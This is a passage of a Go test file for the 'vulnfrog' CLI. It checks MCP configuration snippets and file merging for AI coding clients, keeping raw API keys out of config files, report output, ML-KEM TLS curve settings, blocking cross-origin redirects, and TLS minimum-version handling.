	requireContains(t, out, `"command": "vulnfrog"`)
	if !strings.Contains(out, `"args"`) || !strings.Contains(out, `"mcp"`) {
		t.Fatalf("stdio api-key snippet missing args: %s", out)
	}
	requireContains(t, out, `"VULNFROG_API_KEY": "${VULNFROG_API_KEY}"`)
	requireContains(t, out, `"VULNFROG_URL": "https://vulnfrog.example.com"`)
	requireNotContains(t, out, key)

	code, out, errOut := h.run("mcp-config", "--client", "t3-code", "--url", url, "--write")
	requireCode(t, code, 0)
	requireContains(t, out, "t3_mcp_server_update")
	requireContains(t, out, "Settings -> MCP Servers")
	requireContains(t, out, `"command": "vulnfrog"`)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("--write should not print an error: %s", errOut)
	}

	code, out, _ = h.run("mcp-config", "--client", "t3-code", "--url", url, "--write", "--json")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"client": "t3-code"`)
	requireContains(t, out, `"action": "t3_mcp_server_update"`)
	requireContains(t, out, `"written": false`)
	requireContains(t, out, `"instruction": `)
	requireContains(t, out, `"snippet": `)
}

func TestResolveVulnfrogBinaryPath(t *testing.T) {
	original := resolveExecutable
	t.Cleanup(func() { resolveExecutable = original })

	resolveExecutable = func() (string, error) { return "/home/ops/.local/bin/vulnfrog", nil }
	if got := resolveVulnfrogBinaryPath(); got != "/home/ops/.local/bin/vulnfrog" {
		t.Fatalf("resolved binary = %q, want absolute path", got)
	}

	resolveExecutable = func() (string, error) { return "/tmp/go-build123/b001/vulnfrog.test", nil }
	if got := resolveVulnfrogBinaryPath(); got != "vulnfrog" {
		t.Fatalf("test binary = %q, want vulnfrog", got)
	}

	resolveExecutable = func() (string, error) { return "", fmt.Errorf("boom") }
	if got := resolveVulnfrogBinaryPath(); got != "vulnfrog" {
		t.Fatalf("failed lookup = %q, want vulnfrog", got)
	}
}

func TestMCPConfigWriteOpenCodeAPIKeyRequiresExplicitPath(t *testing.T) {
	h := newCLI(t)
	dir := t.TempDir()
	t.Chdir(dir)
	projectPath := filepath.Join(dir, "opencode.json")
	if err := os.WriteFile(projectPath, []byte(`{"theme":"dark"}`), 0o600); err != nil {
		t.Fatalf("seed opencode config: %v", err)
	}

	code, _, errOut := h.run("mcp-config", "--client", "opencode", "--auth", "api-key",
		"--url", "https://hub.example", "--key", "secret", "--write")
	requireCode(t, code, 1)
	requireContains(t, errOut, "refusing to write a raw API key")
	raw, err := os.ReadFile(projectPath)
	if err != nil {
		t.Fatalf("read opencode config: %v", err)
	}
	if strings.Contains(string(raw), "secret") {
		t.Fatalf("raw API key was written to project config: %s", raw)
	}
}

func TestAwaitingFirstSnapshotDisplay(t *testing.T) {
	hub := newTestHub(t)
	pending := models.Host{
		ID: "hst_new", WorkspaceID: models.DefaultWorkspaceID, Hostname: "new-edge",
		Status: models.HostStatusAwaitingFirstSnapshot, AgentVersion: "0.6.0",
	}
	hub.hosts = append(hub.hosts, pending)
	hub.overview.Hosts = append(hub.overview.Hosts, pending)
	hub.overview.HostCount = 4
	hub.overview.AwaitingFirstSnapshot = 1

	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "2 online / 1 offline / 1 awaiting first snapshot / 4 total")

	code, out, _ = h.run(append([]string{"hosts"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "new-edge")
	requireContains(t, out, "pending")
	requireNotContains(t, out, "0/100")

	code, out, _ = h.run(append([]string{"hosts", "--filter", "at_risk"}, base...)...)
	requireCode(t, code, 0)
	requireNotContains(t, out, "new-edge")
}

func TestMCPConfigTransportStdio(t *testing.T) {
	h := newCLI(t)
	url := "https://hub.example"
	key := "secret-key-value"

	code, out, _ := h.run("mcp-config", "--client", "claude", "--transport", "stdio", "--url", url)
	requireCode(t, code, 0)
	requireContains(t, out, "claude mcp add --transport stdio vulnfrog -- vulnfrog mcp")
	requireContains(t, out, "vulnfrog login <server-url>")
	requireNotContains(t, out, "Authorization")

	code, out, _ = h.run("mcp-config", "--client", "claude", "--transport", "stdio", "--auth", "api-key", "--url", url, "--key", key)
	requireCode(t, code, 0)
	requireContains(t, out, `-e VULNFROG_URL='https://hub.example' -e "VULNFROG_API_KEY=$VULNFROG_API_KEY" -- vulnfrog mcp`)
	requireNotContains(t, out, key)

	code, out, _ = h.run("mcp-config", "--client", "codex", "--transport", "stdio", "--url", url)
	requireCode(t, code, 0)
	requireContains(t, out, "[mcp_servers.vulnfrog]")
	requireContains(t, out, `command = "vulnfrog"`)
	requireContains(t, out, `args = ["mcp"]`)
	requireNotContains(t, out, `url =`)

	code, out, _ = h.run("mcp-config", "--client", "codex", "--transport", "stdio", "--auth", "api-key", "--url", url, "--key", key)
	requireCode(t, code, 0)
	requireContains(t, out, `env = { VULNFROG_URL = "https://hub.example" }`)
	requireContains(t, out, `env_vars = ["VULNFROG_API_KEY"]`)
	requireNotContains(t, out, key)

	code, out, _ = h.run("mcp-config", "--client", "opencode", "--transport", "stdio", "--url", url, "--json")
	requireCode(t, code, 0)
	var openOut struct {
		Transport string `json:"transport"`
		Snippet   string `json:"snippet"`
	}
	if err := json.Unmarshal([]byte(out), &openOut); err != nil {
		t.Fatalf("decode opencode output: %v", err)
	}
	var openCfg struct {
		MCP map[string]struct {
			Type    string   `json:"type"`
			Command []string `json:"command"`
			Enabled bool     `json:"enabled"`
		} `json:"mcp"`
	}
	if err := json.Unmarshal([]byte(openOut.Snippet), &openCfg); err != nil {
		t.Fatalf("decode opencode snippet: %v", err)
	}
	openServer := openCfg.MCP["vulnfrog"]
	if openOut.Transport != "stdio" || openServer.Type != "local" || !openServer.Enabled ||
		len(openServer.Command) != 2 || openServer.Command[0] != "vulnfrog" || openServer.Command[1] != "mcp" {
		t.Fatalf("opencode stdio = %+v / %+v", openOut, openServer)
	}

	for _, client := range []string{"antigravity", "pi"} {
		code, out, _ = h.run("mcp-config", "--client", client, "--transport", "stdio", "--url", url, "--json")
		requireCode(t, code, 0)
		var res struct {
			Transport string `json:"transport"`
			Snippet   string `json:"snippet"`
		}
		if err := json.Unmarshal([]byte(out), &res); err != nil {
			t.Fatalf("decode %s output: %v", client, err)
		}
		var cfg struct {
			MCPServers map[string]struct {
				Command string   `json:"command"`
				Args    []string `json:"args"`
				URL     string   `json:"url"`
			} `json:"mcpServers"`
		}
		if err := json.Unmarshal([]byte(res.Snippet), &cfg); err != nil {
			t.Fatalf("decode %s snippet: %v", client, err)
		}
		server := cfg.MCPServers["vulnfrog"]
		if res.Transport != "stdio" || server.Command != "vulnfrog" || len(server.Args) != 1 || server.Args[0] != "mcp" || server.URL != "" {
			t.Fatalf("%s stdio = %+v / %+v", client, res, server)
		}

		code, out, _ = h.run("mcp-config", "--client", client, "--transport", "stdio", "--auth", "api-key", "--url", url, "--key", key, "--json")
		requireCode(t, code, 0)
		if err := json.Unmarshal([]byte(out), &res); err != nil {
			t.Fatalf("decode %s api-key output: %v", client, err)
		}
		requireContains(t, res.Snippet, `"VULNFROG_URL": "https://hub.example"`)
		requireContains(t, res.Snippet, `"VULNFROG_API_KEY": "`+key+`"`)
	}

	code, _, errOut := h.run("mcp-config", "--client", "claude", "--transport", "bogus", "--url", url)
	requireCode(t, code, 2)
	requireContains(t, errOut, `unknown transport "bogus"`)

	dir := t.TempDir()

	claudePath := filepath.Join(dir, "claude-stdio.json")
	code, _, _ = h.run("mcp-config", "--client", "claude", "--transport", "stdio", "--url", url, "--write", "--path", claudePath)
	requireCode(t, code, 0)
	var claudeCfg struct {
		MCPServers map[string]struct {
			Type    string   `json:"type"`
			Command string   `json:"command"`
			Args    []string `json:"args"`
			URL     string   `json:"url"`
		} `json:"mcpServers"`
	}
	raw, err := os.ReadFile(claudePath)
	if err != nil {
		t.Fatalf("read claude stdio config: %v", err)
	}
	if err := json.Unmarshal(raw, &claudeCfg); err != nil {
		t.Fatalf("decode claude stdio config: %v", err)
	}
	claudeServer := claudeCfg.MCPServers["vulnfrog"]
	if claudeServer.Type != "stdio" || claudeServer.Command != "vulnfrog" || len(claudeServer.Args) != 1 || claudeServer.Args[0] != "mcp" || claudeServer.URL != "" {
		t.Fatalf("claude stdio entry = %+v", claudeServer)
	}

	opencodePath := filepath.Join(dir, "opencode-stdio.json")
	code, _, _ = h.run("mcp-config", "--client", "opencode", "--transport", "stdio", "--auth", "api-key", "--url", url, "--key", key, "--write", "--path", opencodePath)
	requireCode(t, code, 0)
	var openWrite struct {
		MCP map[string]struct {
			Type        string            `json:"type"`
			Command     []string          `json:"command"`
			Enabled     bool              `json:"enabled"`
			Environment map[string]string `json:"environment"`
		} `json:"mcp"`
	}
	raw, err = os.ReadFile(opencodePath)
	if err != nil {
		t.Fatalf("read opencode stdio config: %v", err)
	}
	if err := json.Unmarshal(raw, &openWrite); err != nil {
		t.Fatalf("decode opencode stdio config: %v", err)
	}
	openEntry := openWrite.MCP["vulnfrog"]
	if openEntry.Type != "local" || !openEntry.Enabled || len(openEntry.Command) != 2 || openEntry.Command[0] != "vulnfrog" {
		t.Fatalf("opencode stdio entry = %+v", openEntry)
	}
	if openEntry.Environment["VULNFROG_URL"] != url || openEntry.Environment["VULNFROG_API_KEY"] != key {
		t.Fatalf("opencode stdio environment = %+v", openEntry.Environment)
	}

	piPath := filepath.Join(dir, "pi-stdio.json")
	code, _, _ = h.run("mcp-config", "--client", "pi", "--transport", "stdio", "--auth", "api-key", "--url", url, "--key", key, "--write", "--path", piPath)
	requireCode(t, code, 0)
	var piCfg struct {
		MCPServers map[string]struct {
			Command string            `json:"command"`
			Args    []string          `json:"args"`
			Env     map[string]string `json:"env"`
		} `json:"mcpServers"`
	}
	raw, err = os.ReadFile(piPath)
	if err != nil {
		t.Fatalf("read pi stdio config: %v", err)
	}
	if err := json.Unmarshal(raw, &piCfg); err != nil {
		t.Fatalf("decode pi stdio config: %v", err)
	}
	piEntry := piCfg.MCPServers["vulnfrog"]
	if piEntry.Command != "vulnfrog" || len(piEntry.Args) != 1 || piEntry.Args[0] != "mcp" {
		t.Fatalf("pi stdio entry = %+v", piEntry)
	}
	if piEntry.Env["VULNFROG_URL"] != url || piEntry.Env["VULNFROG_API_KEY"] != key {
		t.Fatalf("pi stdio env = %+v", piEntry.Env)
	}

	codexPath := filepath.Join(dir, "config.toml")
	codexSeed := "model = \"gpt-5\"\n\n[mcp_servers.other]\nurl = \"https://other.example/mcp\"\n"
	if err := os.WriteFile(codexPath, []byte(codexSeed), 0o600); err != nil {
		t.Fatalf("seed codex config: %v", err)
	}
	code, _, _ = h.run("mcp-config", "--client", "codex", "--transport", "stdio", "--url", url, "--write", "--path", codexPath)
	requireCode(t, code, 0)
	raw, err = os.ReadFile(codexPath)
	if err != nil {
		t.Fatalf("read codex stdio config: %v", err)
	}
	merged := string(raw)
	requireContains(t, merged, `model = "gpt-5"`)
	requireContains(t, merged, "[mcp_servers.other]")
	requireContains(t, merged, `command = "vulnfrog"`)
	requireContains(t, merged, `args = ["mcp"]`)
	requireNotContains(t, merged, `url = "https://hub.example/mcp"`)

	code, _, _ = h.run("mcp-config", "--client", "codex", "--transport", "stdio", "--auth", "api-key", "--url", url, "--key", key, "--write", "--path", codexPath)
	requireCode(t, code, 0)
	raw, err = os.ReadFile(codexPath)
	if err != nil {
		t.Fatalf("read rewritten codex stdio config: %v", err)
	}
	merged = string(raw)
	if n := strings.Count(merged, "[mcp_servers.vulnfrog]"); n != 1 {
		t.Fatalf("vulnfrog block appears %d times after rewrite, want 1:\n%s", n, merged)
	}
	requireContains(t, merged, `env = { VULNFROG_URL = "https://hub.example" }`)
	requireContains(t, merged, `env_vars = ["VULNFROG_API_KEY"]`)
	requireNotContains(t, merged, key)
	requireContains(t, merged, "[mcp_servers.other]")
}

func TestMCPConfigWriteCodexTOML(t *testing.T) {
	h := newCLI(t)
	path := filepath.Join(t.TempDir(), "config.toml")
	original := "model = \"gpt-5\"\n\n[mcp_servers.other]\nurl = \"https://other.example/mcp\"\n\n[profiles.default]\nreasoning = \"high\"\n"
	if err := os.WriteFile(path, []byte(original), 0o600); err != nil {
		t.Fatalf("seed codex config: %v", err)
	}

	code, _, _ := h.run("mcp-config", "--client", "codex", "--url", "https://hub.example", "--write", "--path", path)
	requireCode(t, code, 0)
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read codex config: %v", err)
	}
	merged := string(raw)
	for _, want := range []string{`model = "gpt-5"`, "[mcp_servers.other]", "[profiles.default]", `reasoning = "high"`, "[mcp_servers.vulnfrog]", `url = "https://hub.example/mcp"`} {
		requireContains(t, merged, want)
	}
	if n := strings.Count(merged, "[mcp_servers.vulnfrog]"); n != 1 {
		t.Fatalf("vulnfrog block appears %d times, want 1:\n%s", n, merged)
	}
	requireNotContains(t, merged, "bearer_token_env_var")

	backup, err := os.ReadFile(path + ".bak")
	if err != nil {
		t.Fatalf("read codex backup: %v", err)
	}
	if string(backup) != original {
		t.Fatalf("codex backup did not preserve the original:\n%s", backup)
	}

	code, _, _ = h.run("mcp-config", "--client", "codex", "--auth", "api-key", "--url", "https://hub.example", "--write", "--path", path)
	requireCode(t, code, 0)
	raw, err = os.ReadFile(path)
	if err != nil {
		t.Fatalf("read rewritten codex config: %v", err)
	}
	merged = string(raw)
	if n := strings.Count(merged, "[mcp_servers.vulnfrog]"); n != 1 {
		t.Fatalf("vulnfrog block appears %d times after rewrite, want 1:\n%s", n, merged)
	}
	requireContains(t, merged, `bearer_token_env_var = "VULNFROG_API_KEY"`)
	requireContains(t, merged, "[mcp_servers.other]")
	requireContains(t, merged, "[profiles.default]")

	// Duplicate or quoted [mcp_servers.vulnfrog] tables collapse to a single section.
	dupPath := filepath.Join(t.TempDir(), "dup.toml")
	dupSeed := "[ mcp_servers.\"vulnfrog\" ]\nurl = \"https://old1\"\n\n[mcp_servers.other]\nurl = \"https://other\"\n\n[mcp_servers.vulnfrog]\nurl = \"https://old2\"\n"
	if err := os.WriteFile(dupPath, []byte(dupSeed), 0o600); err != nil {
		t.Fatal(err)
	}
	code, _, _ = h.run("mcp-config", "--client", "codex", "--url", "https://hub.example", "--write", "--path", dupPath)
	requireCode(t, code, 0)
	raw, err = os.ReadFile(dupPath)
	if err != nil {
		t.Fatal(err)
	}
	if n := strings.Count(string(raw), "[mcp_servers.vulnfrog]"); n != 1 {
		t.Fatalf("expected 1 [mcp_servers.vulnfrog] header, got %d:\n%s", n, raw)
	}
	if strings.Contains(string(raw), "old1") || strings.Contains(string(raw), "old2") {
		t.Fatalf("stale duplicate codex entries survived:\n%s", raw)
	}
	requireContains(t, string(raw), "[mcp_servers.other]")

	// Nested [mcp_servers.vulnfrog.env] sub-table is dropped cleanly and preceding comments for other tables survive.
	nestedPath := filepath.Join(t.TempDir(), "nested.toml")
	nestedSeed := "[mcp_servers.vulnfrog]\ncommand = \"old\"\n\n[mcp_servers.vulnfrog.env]\nOLD_KEY = \"1\"\n\n# keep this comment\n[mcp_servers.other]\nurl = \"https://other\"\n"
	if err := os.WriteFile(nestedPath, []byte(nestedSeed), 0o600); err != nil {
		t.Fatal(err)
	}
	code, _, _ = h.run("mcp-config", "--client", "codex", "--transport", "stdio", "--auth", "api-key", "--url", "https://hub.example", "--write", "--path", nestedPath)
	requireCode(t, code, 0)
	raw, err = os.ReadFile(nestedPath)
	if err != nil {
		t.Fatal(err)
	}
	requireNotContains(t, string(raw), "[mcp_servers.vulnfrog.env]")
	requireNotContains(t, string(raw), "OLD_KEY")
	requireContains(t, string(raw), "# keep this comment")
	requireContains(t, string(raw), "[mcp_servers.other]")
	requireContains(t, string(raw), `env = { VULNFROG_URL = "https://hub.example" }`)
}

func TestReportCryptoFapolicydAndTags(t *testing.T) {
	hub := newTestHub(t)
	hub.compliance.HostMatrix[0].FapolicydMode = "enforcing"
	hub.compliance.HostMatrix[0].FapolicydIntegrity = "sha256"
	hub.compliance.HostMatrix[1].FapolicydMode = "off"
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"report"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Fleet CBOM &amp; PQC Readiness")
	requireContains(t, out, "PQC readiness")
	requireContains(t, out, "KEX ready")
	requireContains(t, out, "Signatures ready")
	requireContains(t, out, "Libraries ready (capability)")
	requireContains(t, out, "66.7% (2/3 hosts)")
	requireContains(t, out, "50.0% (1/2 hosts, 1 unknown)")
	requireContains(t, out, "n/a (0 assessed, 3 unknown)")
	requireContains(t, out, "TLS PQC endpoints")
	requireContains(t, out, "Host PQC Readiness")
	requireContains(t, out, "Evidence basis")
	requireContains(t, out, "tls:negotiated")
	requireContains(t, out, "bastion-ssh")
	requireContains(t, out, "ssh:configured(mlkem)")
	requireContains(t, out, "X25519MLKEM768")
	requireContains(t, out, "fapolicyd")
	requireContains(t, out, "enforcing (sha256)")
	requireContains(t, out, "env=prod")
	requireContains(t, out, "Tags")

	code, out, _ = h.run(append([]string{"report", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	var bundle struct {
		Crypto *models.CryptoPostureResponse `json:"crypto"`
	}
	if err := json.Unmarshal([]byte(out), &bundle); err != nil {
		t.Fatalf("decode report bundle: %v", err)
	}
	if bundle.Crypto == nil || bundle.Crypto.TLSPQCEnabled != 1 {
		t.Fatalf("report crypto bundle = %+v", bundle.Crypto)
	}
	if bundle.Crypto.PQCReadinessPct != 50 || bundle.Crypto.KEXReady.Pct == nil || *bundle.Crypto.KEXReady.Pct != 66.7 {
		t.Fatalf("report crypto split metrics = %+v", bundle.Crypto)
	}
	if bundle.Crypto.SignatureReady.Pct != nil || bundle.Crypto.SignatureReady.Unknown != 3 {
		t.Fatalf("report signature metric = %+v", bundle.Crypto.SignatureReady)
	}
	if bundle.Crypto.LibraryReady.Pct == nil || *bundle.Crypto.LibraryReady.Pct != 50 {
		t.Fatalf("report library metric = %+v", bundle.Crypto.LibraryReady)
	}
	requireContains(t, out, `"pqc_readiness_pct": 50`)
	requireContains(t, out, `"kex_ready"`)
	requireContains(t, out, `"signature_ready"`)
	requireContains(t, out, `"library_ready"`)
	requireContains(t, out, `"fapolicyd_mode": "enforcing"`)
	requireContains(t, out, `"tags": {`)
}

func TestServerCommandRenameAndNoShim(t *testing.T) {
	t.Parallel()
	var out, errOut bytes.Buffer
	if code := runBinary("vulnfrog", []string{"hub"}, &out, &errOut); code != 2 {
		t.Fatalf("vulnfrog hub exit code = %d, want 2 (stderr: %s)", code, errOut.String())
	}
	requireContains(t, errOut.String(), `unknown command "hub"`)

	out.Reset()
	errOut.Reset()
	if code := runBinary("/usr/local/bin/vulnfrog-hub", []string{"init", "--db", filepath.Join(t.TempDir(), "hub.db")}, &out, &errOut); code != 2 {
		t.Fatalf("vulnfrog-hub init exit code = %d, want 2 (stderr: %s)", code, errOut.String())
	}
	requireContains(t, errOut.String(), `unknown command "init"`)

	out.Reset()
	errOut.Reset()
	if code := runServerCommand(nil, &out, &errOut); code != 0 {
		t.Fatalf("bare server usage exit code = %d", code)
	}
	requireContains(t, out.String(), "vulnfrog server <command>")
}

func TestNewHubClientConfiguresPQCTLS(t *testing.T) {
	t.Parallel()
	c := newHubClient("https://hub.example", "key", nil)
	transport, ok := c.httpClient.Transport.(*http.Transport)
	if !ok {
		t.Fatalf("transport = %T, want *http.Transport", c.httpClient.Transport)
	}
	if transport.TLSClientConfig == nil {
		t.Fatal("TLSClientConfig is nil")
	}
	want := map[tls.CurveID]bool{
		tls.X25519MLKEM768:     true,
		tls.SecP256r1MLKEM768:  true,
		tls.SecP384r1MLKEM1024: true,
	}
	found := false
	for _, curve := range transport.TLSClientConfig.CurvePreferences {
		if want[curve] {
			found = true
		}
	}
	if !found {
		t.Fatalf("curve preferences %v contain no ML-KEM hybrid", transport.TLSClientConfig.CurvePreferences)
	}

	customTransport := &http.Transport{}
	prevCalled := false
	custom := &http.Client{
		Timeout:   7 * time.Second,
		Transport: customTransport,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			prevCalled = true
			return nil
		},
	}
	got := newHubClient("https://hub.example", "key", custom)
	if got.httpClient == custom {
		t.Fatal("newHubClient mutated caller-supplied client instead of cloning")
	}
	if got.httpClient.Timeout != custom.Timeout || got.httpClient.Transport != customTransport {
		t.Fatal("newHubClient did not preserve caller-supplied client settings")
	}
	sameReq, _ := http.NewRequest(http.MethodGet, "https://hub.example/next", nil)
	if err := got.httpClient.CheckRedirect(sameReq, nil); err != nil || !prevCalled {
		t.Fatalf("same-origin redirect err=%v prevCalled=%v, want nil/true", err, prevCalled)
	}
	prevCalled = false
	crossReq, _ := http.NewRequest(http.MethodGet, "https://evil.example/next", nil)
	if err := got.httpClient.CheckRedirect(crossReq, nil); err == nil || prevCalled {
		t.Fatalf("cross-origin redirect err=%v prevCalled=%v, want error/false", err, prevCalled)
	}
	if err := custom.CheckRedirect(crossReq, nil); err != nil || !prevCalled {
		t.Fatalf("original client CheckRedirect mutated: err=%v prevCalled=%v", err, prevCalled)
	}
}

func unsetTestEnv(t *testing.T, key string) {
	t.Helper()
	t.Setenv(key, "")
	if err := os.Unsetenv(key); err != nil {
		t.Fatalf("unset %s: %v", key, err)
	}
}

func writeCLIConfigFile(t *testing.T, body string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "config.yaml")
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatalf("write config: %v", err)
	}
	return path
}

func TestClientTLSMinVersionPrecedence(t *testing.T) {
	t.Run("default is 1.2", func(t *testing.T) {
		unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
		cfg, err := resolveConfigWithTLS("", "", "", "", false, filepath.Join(t.TempDir(), "missing.yaml"))
		if err != nil {
			t.Fatalf("resolveConfigWithTLS: %v", err)
		}
		if cfg.TLSMinVersion != "1.2" {
			t.Fatalf("default tls_min_version = %q, want 1.2", cfg.TLSMinVersion)
		}
	})

	t.Run("YAML is used when env and flag are unset", func(t *testing.T) {
		unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
		path := writeCLIConfigFile(t, "tls_min_version: \"1.3\"\n")
		cfg, err := resolveConfigWithTLS("", "", "", "", false, path)
		if err != nil {
			t.Fatalf("resolveConfigWithTLS: %v", err)
		}
		if cfg.TLSMinVersion != "1.3" {
			t.Fatalf("YAML tls_min_version = %q, want 1.3", cfg.TLSMinVersion)
		}
	})

	t.Run("env overrides YAML", func(t *testing.T) {
		t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "1.3")
		path := writeCLIConfigFile(t, "tls_min_version: \"1.2\"\n")
		cfg, err := resolveConfigWithTLS("", "", "", "", false, path)
		if err != nil {
			t.Fatalf("resolveConfigWithTLS: %v", err)
		}
		if cfg.TLSMinVersion != "1.3" {
			t.Fatalf("env tls_min_version = %q, want 1.3", cfg.TLSMinVersion)
		}
	})

	t.Run("flag overrides env and YAML", func(t *testing.T) {
		t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "1.2")
		path := writeCLIConfigFile(t, "tls_min_version: \"1.2\"\n")
		cfg, err := resolveConfigWithTLS("", "", "", "1.3", true, path)
		if err != nil {
			t.Fatalf("resolveConfigWithTLS: %v", err)
		}
		if cfg.TLSMinVersion != "1.3" {
			t.Fatalf("flag tls_min_version = %q, want 1.3", cfg.TLSMinVersion)
		}

		t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "1.3")
		path13 := writeCLIConfigFile(t, "tls_min_version: \"1.3\"\n")
		cfg, err = resolveConfigWithTLS("", "", "", "1.2", true, path13)
		if err != nil {
			t.Fatalf("resolveConfigWithTLS: %v", err)
		}
		if cfg.TLSMinVersion != "1.2" {
			t.Fatalf("flag tls_min_version = %q, want 1.2", cfg.TLSMinVersion)
		}
	})

	t.Run("explicit empty env rejected even with valid flag", func(t *testing.T) {
		unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
		path := writeCLIConfigFile(t, "tls_min_version: \"1.2\"\n")
		t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "")
		if _, err := resolveConfigWithTLS("", "", "", "1.3", true, path); err == nil || !strings.Contains(err.Error(), "VULNFROG_CLIENT_TLS_MIN_VERSION") {
			t.Fatalf("explicit empty env with valid flag err = %v, want VULNFROG_CLIENT_TLS_MIN_VERSION error", err)
		}
	})

	t.Run("malformed explicit values rejected", func(t *testing.T) {
		unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
		validPath := writeCLIConfigFile(t, "tls_min_version: \"1.2\"\n")

		if _, err := resolveConfigWithTLS("", "", "", "", true, validPath); err == nil {
			t.Fatal("explicit empty flag accepted")
		}
		if _, err := resolveConfigWithTLS("", "", "", "1.1", true, validPath); err == nil {
			t.Fatal("malformed flag accepted")
		}
		t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "1.1")
		if _, err := resolveConfigWithTLS("", "", "", "", false, validPath); err == nil {
			t.Fatal("malformed env accepted")
		}
		unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
		for _, body := range []string{
			"tls_min_version: \"\"\n",
			"tls_min_version: null\n",
			"tls_min_version: \"1.1\"\n",
			"tls_min_version: 1.1\n",
		} {
			path := writeCLIConfigFile(t, body)
			if _, err := resolveConfigWithTLS("", "", "", "", false, path); err == nil {
				t.Fatalf("malformed YAML accepted: %q", body)
			}
		}
	})
}

func TestClientTLSMinVersionCLIWiring(t *testing.T) {
	unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
	hub := newTestHub(t)
	base := []string{"status", "--url", hub.url(), "--key", "test-key"}

	h := newCLI(t)
	code, _, errOut := h.run(append([]string{"--client-tls-min-version", "1.3"}, base...)...)
	requireCode(t, code, 0)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("valid global flag stderr: %s", errOut)
	}

	code, _, errOut = h.run(append([]string{"--client-tls-min-version", "1.1"}, base...)...)
	if code == 0 || !strings.Contains(errOut, "invalid TLS min version") {
		t.Fatalf("invalid global flag code=%d stderr=%s", code, errOut)
	}

	code, _, errOut = h.run("status", "--url", hub.url(), "--key", "test-key", "--client-tls-min-version", "1.3")
	requireCode(t, code, 0)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("valid subcommand flag stderr: %s", errOut)
	}
	code, _, errOut = h.run("status", "--url", hub.url(), "--key", "test-key", "--client-tls-min-version=")
	if code == 0 || !strings.Contains(errOut, "invalid TLS min version") {
		t.Fatalf("empty subcommand flag code=%d stderr=%s", code, errOut)
	}

	t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "1.0")
	code, _, errOut = h.run(base...)
	if code == 0 || !strings.Contains(errOut, "VULNFROG_CLIENT_TLS_MIN_VERSION") {
		t.Fatalf("invalid env code=%d stderr=%s", code, errOut)
	}
}

func TestClientTLS13RejectsTLS12OnlyServer(t *testing.T) {
	unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
	srv := startVersionLockedTLSServer(t, tls.VersionTLS12, tls.VersionTLS12)

	t.Run("hub client with trusted root", func(t *testing.T) {
		roots := x509.NewCertPool()
		roots.AddCert(srv.Certificate())

		c13 := newHubClient(srv.URL, "key", nil, tls.VersionTLS13)
		transport13, ok := c13.httpClient.Transport.(*http.Transport)
		if !ok || transport13.TLSClientConfig == nil {
			t.Fatal("hub client missing TLS config")
		}
		transport13.TLSClientConfig.RootCAs = roots
		transport13.TLSClientConfig.ServerName = "example.com"
		if _, err := c13.Health(context.Background()); err == nil || !strings.Contains(err.Error(), "protocol version") {
			t.Fatalf("TLS 1.3 client error = %v, want protocol version rejection", err)
		}

		c12 := newHubClientFromConfig(CLIConfig{ServerURL: srv.URL, APIKey: "key", TLSMinVersion: "1.2"}, "", nil)
		transport12, ok := c12.httpClient.Transport.(*http.Transport)
		if !ok || transport12.TLSClientConfig == nil {
			t.Fatal("hub client from config missing TLS config")
		}
		if transport12.TLSClientConfig.MinVersion != tls.VersionTLS12 {
			t.Fatalf("TLS min version = %#x, want TLS 1.2", transport12.TLSClientConfig.MinVersion)
		}
		transport12.TLSClientConfig.RootCAs = roots
		transport12.TLSClientConfig.ServerName = "example.com"
		if _, err := c12.Health(context.Background()); err != nil {
			t.Fatalf("TLS 1.2 client failed against TLS 1.2 server: %v", err)
		}
	})

	t.Run("CLI status", func(t *testing.T) {
		h := newCLI(t)
		code, _, errOut := h.run("status", "--url", srv.URL, "--key", "key", "--client-tls-min-version", "1.3")
		if code == 0 || !strings.Contains(errOut, "protocol version") {
			t.Fatalf("status code=%d stderr=%s", code, errOut)
		}
	})

	t.Run("MCP bridge", func(t *testing.T) {
		h := newCLI(t)
		h.app.stdin = strings.NewReader(`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26","capabilities":{},"clientInfo":{"name":"test","version":"1"}}}` + "\n")
		code, out, errOut := h.run("mcp", "--url", srv.URL, "--key", "key", "--client-tls-min-version", "1.3")
		if code != 0 {
			t.Fatalf("mcp code=%d stderr=%s", code, errOut)
		}
		if !strings.Contains(out, "protocol version") {
			t.Fatalf("mcp output missing protocol version error:\nstdout=%s\nstderr=%s", out, errOut)
		}
	})

	t.Run("doctor", func(t *testing.T) {
		h := newCLI(t)
		code, out, errOut := h.run("doctor", "--url", srv.URL, "--key", "key", "--client-tls-min-version", "1.3")
		if code == 0 || (!strings.Contains(out, "protocol version") && !strings.Contains(errOut, "protocol version")) {
			t.Fatalf("doctor code=%d stdout=%s stderr=%s", code, out, errOut)
		}
	})

	t.Run("upgrade download", func(t *testing.T) {
		h := newCLI(t)
		target := filepath.Join(t.TempDir(), "vulnfrog")
